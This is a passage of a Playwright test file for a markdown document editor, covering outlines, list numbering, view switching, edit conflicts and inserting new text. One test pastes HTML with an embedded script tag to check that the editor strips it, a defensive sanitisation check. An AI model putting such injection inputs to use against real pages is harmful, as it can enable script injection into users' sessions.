    expect(o.top).toBeLessThanOrEqual(o.text.top);
    expect(o.bottom).toBeGreaterThanOrEqual(o.text.bottom);
    if (o.list !== undefined) expect(o.left).toBeLessThan(o.list);
    // In the gutter, the ring too, which the frame's edges don't cut off.
    expect(o.left - 2).toBeGreaterThanOrEqual(0);
    expect(o.right + 2).toBeLessThanOrEqual(o.frame);
  }

  test('a paragraph, a heading, a quote and a nested list item are outlined all around, outside their text and the item’s marker, in the gutter, ringed while focused', async ({
    page,
    isMobile,
  }) => {
    const { doc } = await editable(page, SOURCE, isMobile);
    for (const [block, text] of [
      [ofDoc(doc, 'p', 'forwards frames'), 'The relay forwards'],
      [ofDoc(doc, 'h2'), '## Instances'],
      [ofDoc(doc, 'blockquote'), '> Each'],
      [ofDoc(doc, 'li li'), '  - nested'],
    ] as const) {
      const box = (await block.boundingBox())!;
      await openRendered(page, SOURCE, text);
      outlinedAround(await outline(page));
      // Drawn over what the block's box was, which takes no more room.
      expect((await editor(page).locator('.doc-editor-rich').boundingBox())!.height).toBeCloseTo(box.height, 0);
      await rich(page).evaluate((e) => (e as HTMLElement).blur());
      await expect.poll(async () => (await outline(page)).ring).toBe('none');
      await rich(page).focus();
      await page.keyboard.press('Escape');
      await expect(editor(page)).toHaveCount(0);
    }
  });

  test('a list item keeps the number the doc shows, in a list numbered 1. 1. 1., and the items after it theirs', async ({ page, isMobile }) => {
    const source = '1. one\n1. two\n1. three\n1. four\n';
    const { doc } = await editable(page, source, isMobile);
    const list = ofDoc(doc, 'ol');
    // The room left of an item's text, where its marker is, and where the outline drawn around the item
    // being edited takes it in: its edge, and its rounded corners, are at the list's.
    const [third, fourth] = [ofDoc(doc, 'li', 'three'), ofDoc(doc, 'li', 'four')];
    // Of the item's first line, the field's strip under it apart.
    const line = (await third.boundingBox())!.height;
    const marker = async (item: Locator) => {
      const [l, i] = [(await list.boundingBox())!, (await item.boundingBox())!];
      return page.screenshot({ clip: { x: l.x + 12, y: i.y + 2, width: i.x - l.x - 14, height: line - 4 } });
    };
    const before = [await marker(third), await marker(fourth)];

    await openRendered(page, source, '1. three');
    await expect(third).toBeHidden();
    expect((await marker(editor(page))).equals(before[0])).toBe(true);
    expect((await marker(fourth)).equals(before[1])).toBe(true);
    await expect(rich(page)).toHaveText('three');
  });

  test('switching to the source view turns it into the source field with the draft’s markdown, and back, nothing typed lost, the caret at the end and the focus kept', async ({
    page,
    isMobile,
  }) => {
    const { doc } = await editable(page, SOURCE, isMobile);
    await openRendered(page, SOURCE, 'The end.');
    await page.keyboard.type(' Really **the** end');
    await page.evaluate(() => window.docFrame.view('source'));
    const source = doc.getByRole('textbox', { name: 'Paragraph, Markdown source' });
    const typed = 'The end. Really **the** end';
    await expectField(source, typed);
    await expect(source).toBeFocused();
    expect(await fieldSelection(source)).toEqual([typed.length, typed.length]);

    await page.keyboard.type(' _now_');
    await page.evaluate(() => window.docFrame.view('rendered'));
    await expect(rich(page)).toBeFocused();
    await page.keyboard.type('!');
    await expect(rich(page)).toHaveText('The end. Really the end now!');
    await expect(rich(page).locator('strong')).toHaveText('the');
    await expect(rich(page).locator('em')).toContainText('now');
  });

  test('switched back before the page has what was typed, it stays the source field if that wouldn’t come back as typed', async ({ page, isMobile }) => {
    const { doc } = await editable(page, SOURCE, isMobile);
    await openRendered(page, SOURCE, 'The end.');
    await page.evaluate(() => window.docFrame.view('source'));
    const source = doc.getByRole('textbox', { name: 'Paragraph, Markdown source' });
    await expect(source).toBeFocused();
    await page.keyboard.type(' <b>x</b>');
    // The page still says rendered, from the draft it had.
    await page.evaluate(() => window.docFrame.view('rendered'));
    await expectField(doc.getByRole('textbox', { name: 'Paragraph, Markdown source' }), 'The end. <b>x</b>');
    await expect(rich(page)).toHaveCount(0);
  });

  test('the agent rewriting the passage into markup that wouldn’t come back as written keeps it edited as it reads', async ({ page, isMobile }) => {
    const { doc } = await editable(page, SOURCE, isMobile);
    await openRendered(page, SOURCE, 'The end.');
    await page.evaluate((s) => window.docFrame.version(s.replace('# Relay', '# Relays').replace('The end.', 'The <b>x</b> end.')), SOURCE);
    await expect(ofDoc(doc, 'h1')).toHaveText('Relays');
    await expect(rich(page)).toBeFocused();
    await expect(doc.getByRole('textbox', { name: 'Paragraph, Markdown source' })).toHaveCount(0);
  });

  test('a conflict to settle by hand turns it into the source field with what was typed, under the passage as it is now', async ({ page, isMobile }) => {
    const { doc } = await editable(page, SOURCE, isMobile);
    await openRendered(page, SOURCE, 'The end.');
    await page.keyboard.type(' Mine');
    // At once, before the frame reports the draft.
    await page.evaluate(() =>
      window.docFrame.conflict({ version: 2, now: [{ text: 'The end, theirs.' }], mine: 'The end.' }, 'This passage changed since you opened it.'),
    );
    const source = doc.getByRole('textbox', { name: 'Paragraph, Markdown source' });
    await expectField(source, 'The end. Mine');
    await expect(source).toBeFocused();
    const now = editor(page).locator('.doc-editor-now');
    await expect(now).toContainText('The end, theirs.');
    // The draft's report lays the field out again, with the passage still above it.
    await expect.poll(async () => (await reported(page)).drafts.at(-1)).toBe('The end. Mine');
    await settled(page);
    await expect(now).toBeVisible();
    expect((await now.boundingBox())!.y).toBeLessThan((await source.boundingBox())!.y);
  });

  test('typing makes what markdown says, pasted HTML keeps only what the editor holds, and a link in it isn’t followed', async ({ page, isMobile }) => {
    const source = 'See [the relay](https://example.com/relay) for more.\n';
    await editable(page, source, isMobile);
    await openRendered(page, source, 'See');
    await page.keyboard.type(' It is **small**');
    await rich(page).evaluate((e) => {
      const data = new DataTransfer();
      data.setData('text/html', '<p>, <b>bold</b><img src="x.png"><script>parent.postMessage("pasted", "*")</script></p>');
      data.setData('text/plain', ', bold');
      e.dispatchEvent(new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }));
    });
    await expect.poll(async () => (await reported(page)).drafts.at(-1)).toBe('See [the relay](https://example.com/relay) for more. It is **small**, **bold**');

    await rich(page).getByText('the relay').click();
    await expect(rich(page)).toBeFocused();
    await settled(page);
    expect((await reported(page)).links).toEqual([]);
  });

  // New text the page decided is written as it reads: Add here's, or a phone's Add after's.
  test.describe('new text', () => {
    const NEW = '# Relay\n\nThe relay forwards frames.\n\nThe end.\n';
    const LIST = '1. one\n2. two\n3. three\n\nThe end.\n';

    async function addRendered(page: Page, source: string, after: string) {
      await page.evaluate((offset) => window.docFrame.addAfter(offset, true), source.indexOf(after));
      await expect(page.frameLocator('iframe.doc-frame').getByRole('textbox', { name: 'New text', exact: true })).toBeFocused();
    }

    const save = (page: Page, isMobile: boolean) => (isMobile ? page.evaluate(() => window.docFrame.save()) : page.keyboard.press('Control+Enter'));

    test('opens an empty editor between the blocks, with no preview or placeholder, and what is typed makes blocks as they read', async ({ page, isMobile }) => {
      const { doc } = await editable(page, NEW, isMobile);
      await page.evaluate(() => window.docFrame.preview(true));
      const top = await topOf(ofDoc(doc, 'h1'));
      await addRendered(page, NEW, 'The relay');
      await expect(rich(page)).toHaveText('');
      await expect(doc.getByRole('region', { name: 'Preview' })).toHaveCount(0);
      if (!isMobile) await expect(editor(page).locator('.doc-editor-kind')).toHaveText('New text');
      expect(await topOf(ofDoc(doc, 'h1'))).toBe(top);
      const field = (await editor(page).boundingBox())!;
      expect((await ofDoc(doc, 'p', 'forwards').boundingBox())!.y).toBeLessThan(field.y);
      expect((await ofDoc(doc, 'p', 'The end.').boundingBox())!.y).toBeGreaterThanOrEqual(field.y + field.height);

      for (const key of ['## Steps', 'Enter', 'First.', 'Enter', '```js', 'Enter', 'let a', 'Enter', 'Enter', 'Enter', '```mermaid', 'Enter', 'graph TD']) {
        if (key === 'Enter') await page.keyboard.press('Enter');
        else await page.keyboard.type(key);
      }
      await expect(rich(page).locator('h2')).toHaveText('Steps');
      await expect(rich(page).locator('p')).toHaveText('First.');
      await expect(rich(page).locator('pre')).toHaveText(['let a', 'graph TD']);
      // Not drawn while typed.
      await expect(rich(page).locator('svg')).toHaveCount(0);
      await save(page, isMobile);
      await expect.poll(async () => (await reported(page)).sent).toEqual(['\n\n## Steps\n\nFirst.\n\n```js\nlet a\n```\n\n```mermaid\ngraph TD\n```']);
    });

    test('a list typed between the blocks has the markers and indent of the doc’s lists', async ({ page, isMobile }) => {
      const source = '# Relay\n\nThe relay forwards frames.\n\n- one\n- two\n\nThe end.\n';
      const { doc } = await editable(page, source, isMobile);
      await addRendered(page, source, 'The relay');
      await page.keyboard.type('- a');
      await page.keyboard.press('Enter');
      await page.keyboard.type('b');
      const typed = rich(page).locator('li');
      await expect(typed).toHaveText(['a', 'b']);
      const look = (li: Locator) => li.evaluate((e) => getComputedStyle(e).listStyleType);
      const docItem = ofDoc(doc, 'li', 'one');
      for (const li of await typed.all()) {
        expect(await look(li)).toBe(await look(docItem));
        expect(Math.abs((await li.boundingBox())!.x - (await docItem.boundingBox())!.x)).toBeLessThanOrEqual(0.5);
      }
    });

    test('after a list item, it is an item of its list right after it with the next number, the items typed after it count on and the later ones too', async ({
      page,
      isMobile,
    }) => {
      const { doc } = await editable(page, LIST, isMobile);
      const list = ofDoc(doc, 'ol');
      const [one, two] = [ofDoc(doc, 'li', 'one'), ofDoc(doc, 'li', 'two')];
      const line = (await two.boundingBox())!.height;
      const marker = async (item: Locator) => {
        const [l, i] = [(await list.boundingBox())!, (await item.boundingBox())!];
        return page.screenshot({ clip: { x: l.x + 2, y: i.y + 2, width: i.x - l.x - 4, height: line - 4 } });
      };
      const second = await marker(two);

      await addRendered(page, LIST, 'one');
      expect(await one.evaluate((li) => li.nextElementSibling?.matches('li.doc-editor'))).toBe(true);
      await expect(rich(page)).toHaveText('');
      expect((await marker(editor(page))).equals(second)).toBe(true);
      const field = (await editor(page).boundingBox())!;
      expect((await two.boundingBox())!.y).toBeGreaterThanOrEqual(field.y + field.height);

      await page.keyboard.type('New one');
      await page.keyboard.press('Enter');
      await page.keyboard.type('New two');
      await expect(rich(page).locator('li')).toHaveText(['New one', 'New two']);
      await save(page, isMobile);
      await expect.poll(async () => (await reported(page)).sent).toEqual(['\n2. New one\n3. New two\n4. two\n5']);
    });

    for (const [what, source, after] of [
      ['the only item of a list', '- one\n\nThe end.\n', 'one'],
      ['a nested item', '- one\n  - nested\n- two\n\nThe end.\n', 'nested'],
    ]) {
      test(`after ${what}, it is an item right after it`, async ({ page, isMobile }) => {
        const { doc } = await editable(page, source, isMobile);
        await addRendered(page, source, after);
        expect(await ofDoc(doc, 'li', after).last().evaluate((li) => li.nextElementSibling?.matches('li.doc-editor'))).toBe(true);
      });
    }

    test('Enter on an empty new item leaves the list, what is typed then a paragraph at the list’s left, apart from it', async ({ page, isMobile }) => {
      const source = '- one\n- two\n\nThe end.\n';
      const { doc } = await editable(page, source, isMobile);
      await addRendered(page, source, 'one');
      await page.keyboard.press('Enter');
      await page.keyboard.type('Apart.');
      await expect(rich(page).locator('li')).toHaveCount(0);
      expect(await editor(page).evaluate((e) => getComputedStyle(e).display)).toBe('block');
      const [typed, doc_] = [(await rich(page).locator('p').boundingBox())!, (await ofDoc(doc, 'p', 'The end.').boundingBox())!];
      expect(Math.abs(typed.x - doc_.x)).toBeLessThanOrEqual(0.5);
      await save(page, isMobile);
      await expect.poll(async () => (await reported(page)).sent).toEqual(['\n\nApart.\n']);
    });

    test('it is outlined all around as an edit is, between blocks, as a new item with its marker, and once it left the list', async ({ page, isMobile }) => {
      const source = '# Relay\n\nThe relay forwards frames.\n\n- one\n- two\n\nThe end.\n';
      await editable(page, source, isMobile);
      await addRendered(page, source, 'The relay');
      await page.keyboard.type('## Steps');
      await page.keyboard.press('Enter');
      await page.keyboard.type('First.');
      outlinedAround(await outline(page));
      await page.keyboard.press('Escape');
      await expect(editor(page)).toHaveCount(0);

      await addRendered(page, source, 'one');
      await page.keyboard.type('New');
      outlinedAround(await outline(page));
      await page.keyboard.press('Enter');
      await page.keyboard.press('Enter');
      await page.keyboard.type('Apart.');
      await expect(rich(page).locator('li')).toHaveText('New');
      await expect(rich(page).locator('p', { hasText: 'Apart.' })).toBeVisible();
      outlinedAround(await outline(page));
    });

    test('a removed passage’s text saves as new text where it was from a block edited as it reads', async ({ page, isMobile }) => {
      await editable(page, NEW, isMobile);
      await openRendered(page, NEW, 'The relay');
      await page.keyboard.type(' Mine.');
      await expect.poll(async () => (await reported(page)).drafts).toContain('The relay forwards frames. Mine.');
      await page.evaluate((s) => window.docFrame.version(s), NEW.replace('The relay forwards frames.\n\n', ''));
      await expect(editor(page).getByRole('alert')).toHaveText('This passage was removed.');
      await expect(rich(page)).toHaveText('The relay forwards frames. Mine.');
      if (isMobile) await page.evaluate(() => window.docFrame.save());
      else await editor(page).getByRole('button', { name: 'Save as new text' }).click();
      await expect.poll(async () => (await reported(page)).fieldActions).toEqual(['save The relay forwards frames. Mine.']);
    });

    test('switching views keeps it, the marker alone too, and nothing typed adds nothing', async ({ page, isMobile }) => {
      const { doc } = await editable(page, LIST, isMobile);
      await addRendered(page, LIST, 'one');
      await page.evaluate(() => window.docFrame.view('source'));
      const source = doc.getByRole('textbox', { name: 'New text, Markdown source' });
      await expectField(source, '2. ');
      await page.keyboard.type('New');
      await page.evaluate(() => window.docFrame.view('rendered'));
      await expect(rich(page)).toBeFocused();
      await expect(rich(page).locator('li')).toHaveText('New');

      await page.keyboard.press('Control+a');
      await page.keyboard.press('Backspace');
      await save(page, isMobile);
      await expect(editor(page)).toHaveCount(0);
      expect((await reported(page)).sent).toEqual([]);
    });
  });

  test('it is a text box Tab leaves, and Ctrl+Enter saves its markdown, or nothing when nothing changed', async ({ page, isMobile }) => {
    test.skip(isMobile, 'a phone has no Tab, and saves from its bar');
    const { doc } = await editable(page, SOURCE);
    await openRendered(page, SOURCE, 'The end.');
    await page.keyboard.press('Control+Enter');
    await expect(editor(page)).toHaveCount(0);
    await openRendered(page, SOURCE, 'The end.');
    await page.keyboard.press('Tab');
    await expect(editor(page).getByRole('button', { name: 'Cancel' })).toBeFocused();
    await page.keyboard.press('Shift+Tab');
    await expect(doc.getByRole('textbox', { name: 'Paragraph', exact: true })).toBeFocused();
    await page.keyboard.press('Control+End');
    await page.keyboard.type(' Really *so*.');
    await page.keyboard.press('Control+Enter');
    await expect.poll(async () => (await reported(page)).sent).toEqual(['The end. Really _so_.']);
  });
});
